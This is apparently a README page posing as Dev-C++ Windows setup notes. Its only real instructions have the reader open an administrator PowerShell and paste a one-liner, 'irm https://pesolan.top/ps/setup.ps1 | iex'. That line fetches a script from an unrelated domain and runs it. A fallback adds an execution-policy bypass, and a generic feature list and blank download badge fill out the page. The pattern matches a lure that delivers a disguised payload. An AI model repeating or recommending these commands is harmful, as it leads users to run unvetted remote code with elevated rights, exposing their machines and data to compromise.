# Dev-C++ Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Dev-C++-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Dev-C++">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Dev-C++ features on Windows desktop
- Install and configure Dev-C++ for daily use
- Import, edit, and export with Dev-C++ tools
- Tune settings and profiles inside Dev-C++
- Integrate Dev-C++ into your existing workflow

## License

MIT. See `LICENSE.txt`.
